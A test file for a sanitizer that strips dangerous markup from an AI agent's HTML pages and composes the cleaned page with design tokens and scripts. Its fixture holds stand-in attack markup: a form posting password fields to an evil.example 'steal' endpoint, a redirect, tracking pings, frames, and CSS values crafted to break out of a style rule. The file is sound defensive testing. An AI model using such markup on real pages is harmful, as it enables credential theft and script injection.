// @vitest-environment happy-dom
// The cleaner takes out of an agent's page what would load, frame, navigate, submit or ask for a password, and keeps
// what a view is made of: its scripts, its styles, its inline handlers.
import { expect, test } from "vitest";
import { clean } from "./clean.ts";
import { compose, tokenRule, usesD3 } from "./compose.ts";
import { VIEW_TOKENS } from "./tokens.ts";

const PAGE = `<!doctype html><html lang="fr" class="wide" data-theme="dark"><head>
<meta http-equiv="refresh" content="0;url=https://evil.example/">
<meta charset="utf-8"><base href="https://evil.example/">
<link rel="stylesheet" href="https://evil.example/a.css"><link rel="prefetch" href="/x">
<style>.d { color: var(--primary) }</style>
<script>window.drawn = 1;</script>
</head><body class="page" onload="draw()">
<iframe src="https://evil.example/"></iframe><iframe srcdoc="<p>x</p>"></iframe>
<object data="x.swf"></object><embed src="x.swf"><frameset></frameset><portal src="/p"></portal>
<form action="https://evil.example/steal" target="_top" method="post">
  <input type="password" name="p"><input type="PASSWORD" name="q"><input name="who" autofocus>
  <button formaction="https://evil.example/b" formtarget="_blank">Go</button>
</form>
<a href="https://example.com/" target="_blank" ping="https://evil.example/ping">site</a>
<p class="d" onclick="mark(this)">Notice of 4 March</p>
<template><iframe></iframe><p>kept</p></template>
<script src="chart.js"></script>
<script>d3.select("svg")</script>
</body></html>`;

test("the cleaner strips meta refresh, base, link, iframe, object, embed, form targets, a[target] and passwords", () => {
  const page = clean(PAGE, new DOMParser());
  const all = page.head + page.body;
  for (const gone of [
    "<meta",
    "<base",
    "<link",
    "<iframe",
    "srcdoc",
    "<object",
    "<embed",
    "<frameset",
    "<portal",
    'type="password"',
    'type="PASSWORD"',
    "action=",
    "formaction",
    "formtarget",
    "target=",
    "ping=",
    "autofocus",
    "evil.example",
  ])
    expect(all, gone).not.toContain(gone);
});

test("the cleaner keeps the page's scripts, styles, inline handlers, form fields and words", () => {
  const page = clean(PAGE, new DOMParser());
  expect(page.head).toContain("<style>.d { color: var(--primary) }</style>");
  expect(page.head).toContain("<script>window.drawn = 1;</script>");
  expect(page.body).toContain('<script src="chart.js"></script>');
  expect(page.body).toContain('onclick="mark(this)"');
  expect(page.body).toContain('<input name="who">');
  expect(page.body).toContain(">Go</button>");
  expect(page.body).toContain('<a href="https://example.com/">site</a>');
  expect(page.body).toContain("<p>kept</p>");
  // <html> keeps its class, never its lang or theme; <body> keeps everything, its onload too
  expect(page.htmlAttrs).toEqual([["class", "wide"]]);
  expect(page.bodyAttrs).toEqual([
    ["class", "page"],
    ["onload", "draw()"],
  ]);
});

test("the page is written after the design tokens, the lent ones, the kit's sheet, the faces, the kit and d3, in that order", () => {
  const page = clean(PAGE, new DOMParser());
  const fonts = '@font-face { src: url("/fonts/AnekLatin-var-latin.woff2"); }';
  const html = compose({
    page,
    tokens: { "--primary": "#23201d" },
    theme: "dark",
    lang: "hi",
    origin: "clauseo-page://localhost",
    fontsCss: fonts,
  });
  expect(
    html.startsWith('<!doctype html><html lang="hi" data-theme="night" class="wide"><head>'),
  ).toBe(true);
  const at = (s: string) => {
    const i = html.indexOf(s);
    expect(i, s).toBeGreaterThan(-1);
    return i;
  };
  const order = [
    '<meta http-equiv="x-dns-prefetch-control" content="off">',
    '<link rel="stylesheet" href="clauseo-page://localhost/view/tokens.css">',
    '<style data-clauseo="tokens">:root:root:root{--primary:#23201d}</style>',
    '<link rel="stylesheet" href="clauseo-page://localhost/view/kit.css">',
    'url("clauseo-page://localhost/fonts/AnekLatin-var-latin.woff2")',
    '<script src="clauseo-page://localhost/view/kit.js"></script>',
    '<script src="clauseo-page://localhost/view/d3.js"></script>',
    "<script>window.drawn = 1;</script>",
    '<body class="page" onload="draw()">',
  ].map(at);
  expect([...order].sort((a, b) => a - b)).toEqual(order);
});

test("the tokens' rule takes only lent names, and no value that could end its rule or its sheet", () => {
  expect(VIEW_TOKENS).toContain("--primary");
  const rule = tokenRule({
    "--primary": "#23201d",
    "--s3": " 12px ",
    "--not-lent": "red",
    "--surface": "red; } body { display: none",
    "--well": "</style><script>x()</script>",
    "--ground": "url(x)\\",
  });
  expect(rule).toBe(":root:root:root{--primary:#23201d;--s3:12px}");
});

test("d3 is written only for a page that uses it; the head turns DNS prefetching off before the page's markup", () => {
  const plain = clean("<p>No chart here; we compared d3 with nothing.</p>", new DOMParser());
  const html = compose({
    page: plain,
    tokens: {},
    theme: "light",
    lang: "en",
    origin: "clauseo-page://localhost",
    fontsCss: "",
  });
  expect(html).not.toContain("/view/d3.js");
  expect(html.indexOf('<meta http-equiv="x-dns-prefetch-control" content="off">')).toBeLessThan(
    html.indexOf("<p>No chart"),
  );
  const page = (markup: string) => clean(markup, new DOMParser());
  expect(usesD3(page("<script>const x = d3.scaleLinear()</script>"))).toBe(true);
  expect(usesD3(page('<script>d3["select"]("svg")</script>'))).toBe(true);
  expect(usesD3(page("<body onload=\"d3.select('svg')\"></body>"))).toBe(true);
  expect(usesD3(page("<p>d3 is a library</p><script>sd3.x = 1</script>"))).toBe(false);
});
